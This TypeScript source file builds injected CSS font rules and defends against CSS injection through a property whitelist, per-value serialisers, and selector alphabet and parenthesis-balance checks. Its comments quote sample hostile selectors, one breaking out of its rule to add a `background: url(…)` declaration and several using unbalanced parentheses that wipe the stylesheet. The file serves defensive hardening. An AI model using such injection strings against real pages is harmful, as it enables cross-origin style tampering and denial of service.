/**
 * One serialiser per whitelisted property.
 *
 * A total `Record` over {@link WhitelistedProperty} pinned by `satisfies`:
 * adding a property to {@link WHITELISTED_PROPERTIES} fails to compile HERE
 * until it has a serialiser, so a new property cannot reach the output through
 * a default branch. That is the `FONT_MIME_TYPES` pattern, and the runtime is
 * hardened the same way and for the same reasons stated there — both halves of
 * the type-level guarantee are erasure-only:
 *
 *   - `Object.create(null)`: a plain object literal inherits
 *     `Object.prototype`, so a `property` of `'toString'` arriving over a
 *     message boundary would resolve to a FUNCTION. With a null prototype an
 *     unknown key is `undefined`. Stated honestly: gate 1 rejects those keys
 *     first, so this lock is UNREACHABLE from outside the module and swapping
 *     it for `{}` is a mutation the suite does not catch (reported as such).
 *     It stays because gate 1 and this table are two independent things a
 *     future edit can change separately, and because encode.ts's
 *     `FONT_MIME_TYPES` made the same call for the same reason.
 *   - `Object.freeze`: `Readonly<…>` is compile-time only, and one cast would
 *     otherwise let a caller repoint `font-family` at a pass-through for the
 *     life of the process.
 */
const SERIALIZERS: Readonly<Record<WhitelistedProperty, ValueSerializer>> = Object.freeze(
  Object.assign(Object.create(null) as Record<WhitelistedProperty, ValueSerializer>, {
    'font-family': serializeFontFamily,
    'font-weight': serializeFontWeight,
    'font-size': serializeFontSize,
    'line-height': serializeLineHeight,
    'letter-spacing': serializeLetterSpacing,
    'font-style': serializeFontStyle,
    'font-feature-settings': serializeFontFeatureSettings,
    'font-variation-settings': serializeFontVariationSettings,
  } satisfies Record<WhitelistedProperty, ValueSerializer>),
);

// ---------------------------------------------------------------------------
// Declarations
// ---------------------------------------------------------------------------

/**
 * A candidate declaration. Both fields are typed loosely on purpose: this is
 * the untrusted boundary, and `property: string` / `value: unknown` is what a
 * message payload or a stored capture actually looks like once it has crossed
 * a JS boundary — the same posture `parseCapture` takes.
 */
export type DeclarationInput = { property: string; value: unknown };

/** A declaration that passed all three gates. `value` is CSS text, safe to emit. */
export type Declaration = { property: WhitelistedProperty; value: string };

/**
 * Run one candidate through all three gates. `null` means "drop this
 * declaration" and is the answer for every failure — an unknown property, a
 * value its serialiser refused, or (unreachably, by construction) a serialiser
 * output that fails {@link SAFE_DECLARATION_VALUE}.
 *
 * Never throws. A hostile capture must not be able to turn apply into an
 * exception any more than into an injection.
 */
export function serializeDeclaration(property: string, value: unknown): Declaration | null {
  if (!isWhitelistedProperty(property)) return null;
  const serialized = SERIALIZERS[property](value);
  if (serialized === null) return null;
  // Gate 3. See the file header: redundant with a correct serialiser, which is
  // precisely why it is here. The emptiness check is part of the gate rather
  // than of the grammar because `SAFE_DECLARATION_VALUE` is a `(...)*` and
  // therefore matches `''` — a value that would emit `prop:  !important`,
  // which is not an escape but is not something this module should ever put in
  // the string M4-5 persists.
  if (serialized.length === 0) return null;
  if (!SAFE_DECLARATION_VALUE.test(serialized)) return null;
  return { property, value: serialized };
}

/**
 * Serialise a list of candidates into the declarations of one rule.
 *
 * Duplicates collapse LAST-WINS, matching how a browser resolves two
 * declarations of the same property in one block, and output is ordered by
 * {@link WHITELISTED_PROPERTIES} rather than by input order. Both together
 * make the emitted text a pure function of the SET of accepted declarations —
 * which matters beyond tidiness: M4-5 persists the exact injected CSS string
 * and reverts by matching it, so two applies of the same capture have to
 * produce the same bytes.
 */
export function buildDeclarations(inputs: readonly DeclarationInput[]): Declaration[] {
  const accepted = new Map<WhitelistedProperty, string>();
  for (const input of inputs) {
    const declaration = serializeDeclaration(input.property, input.value);
    if (declaration !== null) accepted.set(declaration.property, declaration.value);
  }
  const out: Declaration[] = [];
  for (const property of WHITELISTED_PROPERTIES) {
    const value = accepted.get(property);
    if (value !== undefined) out.push({ property, value });
  }
  return out;
}

// ---------------------------------------------------------------------------
// Selectors and rules
// ---------------------------------------------------------------------------

/**
 * The characters a selector may contain: identifiers plus the combinators,
 * pseudo-class syntax and grouping M4-2's role rules need.
 *
 * Quotes, backslashes, braces, semicolons, `@`, `<`, `>` (as a raw character —
 * the child combinator is included deliberately below) and attribute-selector
 * brackets are all absent.
 *
 * ## Why a selector is validated at all
 *
 * Selectors are M4-2's business and are expected to be fixed literals from
 * this codebase, so this looks like a guard against ourselves. It is, and it
 * guards against a specific, plausible mistake: `TypeToken.sampleSelector` is
 * CAPTURED FROM THE SOURCE PAGE (types/capture.ts), sits in the same struct as
 * `family` and `size`, and is exactly what someone building role-scoped rules
 * would reach for to scope a rule "the way the source page had it". A hostile
 * `sampleSelector` of `x { } * { background: url(…) } .y` is the same
 * cross-origin escape as a hostile family name, arriving through the one field
 * that never touches a value serialiser.
 *
 * ## What this is NOT
 *
 * A CONTAINMENT check, not a selector grammar. `,` and `>` are in the alphabet
 * and `,` on its own passes, producing a rule a CSS engine then discards whole
 * — junk in the persisted string, but not an escape.
 *
 * ## The paren rule, and the claim that used to stand here
 *
 * This comment used to say a malformed selector "takes its own declarations
 * down with it and cannot reach past its braces". THAT WAS FALSE, and review
 * found it. `(` and `)` are in the alphabet because M4-2 needs `:not(.icon)`
 * and `:nth-child(2n)` — and an UNBALANCED `(` opens a CSS simple block that
 * consumes the rule's own `}` and keeps consuming. Measured in Chromium 151:
 *
 *     a( { font-family: … !important }
 *     .safe { font-size: 32px !important }   ← also destroyed
 *
 * parses to ZERO rules. Same for `*(`, `:not(`, `x:has(`, `a(b` and `a)b(`.
 * The impact is denial rather than escalation — no non-whitelisted property
 * ever appears — but one hostile `TypeToken.sampleSelector` silently deletes
 * the ENTIRE injected stylesheet, and M4-5 byte-compares that string to
 * revert, so a deleted stylesheet is a revert that cannot match.
 *
 * {@link hasBalancedParens} is the fix. Dropping `(`/`)` from the alphabet was
 * rejected as the fix because it would take `:not(.icon)` with it.
 *
 * What this function guarantees, stated as narrowly as it deserves: an emitted
 * selector can neither terminate the rule it heads nor open a block that
 * outlives it. Whether it is well-formed, and whether it targets what SPEC
 * §6.5 means it to, is M4-2's job.
 */
const SAFE_SELECTOR = /^[A-Za-z0-9 _.#:>+~*(),-]+$/;

/**
 * Whether `selector` may be emitted. Rejects the empty string, a
 * whitespace-only string, anything over {@link MAX_SELECTOR_LENGTH}, anything
 * outside {@link SAFE_SELECTOR}'s alphabet, and anything whose parentheses do
 * not balance.
 *
 * The whitespace-only case came from the selector fuzz corpus rather than from
 * design: a lone space passes the alphabet check and yields
 * `  { font-weight: 400 !important }`, which parses to zero rules. Harmless,
 * but a rule that can never match has no business in the CSS string M4-5
 * persists and compares byte-for-byte.
 */
/**
 * Whether every `(` in `selector` is closed, and none closes before it opens.
 *
 * `a)b(` has as many of each and is still rejected: the running depth goes
 * negative at the `)`, which is a `)` that terminates nothing followed by a
 * `(` that opens a block reaching past the rule.
 */
function hasBalancedParens(selector: string): boolean {
  let depth = 0;
  for (const character of selector) {
    if (character === '(') depth += 1;
    else if (character === ')') {
      depth -= 1;
      if (depth < 0) return false;
    }
  }
  return depth === 0;
}

export function isSafeSelector(selector: string): boolean {
  if (selector.length > MAX_SELECTOR_LENGTH) return false;
  if (selector.trim().length === 0) return false;
  if (!SAFE_SELECTOR.test(selector)) return false;
  return hasBalancedParens(selector);
}

/** One rule to emit. */
export type StyleRuleInput = {
  selector: string;
  declarations: readonly DeclarationInput[];
  /**
   * Defaults to `true`. SPEC §6.5 requires every emitted declaration to carry
   * `!important` — "you're fighting the page's own author styles" — and a
   * caller who forgets it gets a stylesheet that looks correct and does
   * nothing, so the default is the specified behaviour and opting out is the
   * explicit act.
   */
  important?: boolean;
};

/**
 * Build one style rule, or `null` if the selector is unsafe or no declaration
 * survived. A rule with an empty body is not emitted: it would be legal CSS
 * and pure noise in the string M4-5 has to persist and compare.
 *
 * The template literals below are the only interpolation in this module, and
 * every operand is either this file's own punctuation, one of the eight
 * property literals, a selector that passed {@link isSafeSelector}, or a value
 * that passed {@link SAFE_DECLARATION_VALUE}.
 */
export function buildStyleRule(rule: StyleRuleInput): string | null {
  if (!isSafeSelector(rule.selector)) return null;
  const declarations = buildDeclarations(rule.declarations);
  if (declarations.length === 0) return null;
  const suffix = rule.important === false ? '' : ' !important';
  const body = declarations
    .map((declaration) => `${declaration.property}: ${declaration.value}${suffix}`)
    .join('; ');
  return `${rule.selector} { ${body} }`;
}

/**
 * Build a stylesheet from several rules, skipping any that produced nothing.
 * One rule per line — the newlines are this file's own, never a value's, which
 * is what keeps "the output contains no newline inside a string" checkable.
 */
export function buildStylesheet(rules: readonly StyleRuleInput[]): string {
  const emitted: string[] = [];
  for (const rule of rules) {
    const text = buildStyleRule(rule);
    if (text !== null) emitted.push(text);
  }
  return emitted.length === 0 ? '' : `${emitted.join('\n')}\n`;
}

// ---------------------------------------------------------------------------
// TypeToken → declarations
// ---------------------------------------------------------------------------

/**
 * The one place `TypeToken`'s fields are mapped onto CSS properties and units.
 *
 * Centralised so the unit decisions live next to each other and next to the
 * serialisers that enforce them: `size` is px, `lineHeight` is a unitless
 * ratio, `letterSpacing` is em — exactly as types/capture.ts documents them.
 * A caller assembling these by hand is where a `line-height: 16px` would come
 * from.
 *
 * `stack` is used for `font-family`, not `family`: `TypeToken.stack` is
 * documented as "the full declared font-family fallback stack, at least the
 * resolved family itself", and `parseCapture` rejects an empty one, so it is
 * both the more complete value and the one guaranteed to be non-empty.
 * `font-style` is absent because `TypeToken` has no style field — M3's
 * `FontDescriptor` carries that, and pairing the two is M4-4's composition
 * step, not this mapping's.
 *
 * Nothing here validates. Every value goes through its serialiser downstream;
 * the fields are typed only because `TypeToken` is.
 */
export function declarationsForTypeToken(token: TypeToken): DeclarationInput[] {
  return [
    { property: 'font-family', value: token.stack },
    { property: 'font-weight', value: token.weight },
    { property: 'font-size', value: token.size },
    { property: 'line-height', value: token.lineHeight },
    { property: 'letter-spacing', value: token.letterSpacing },
  ];
}
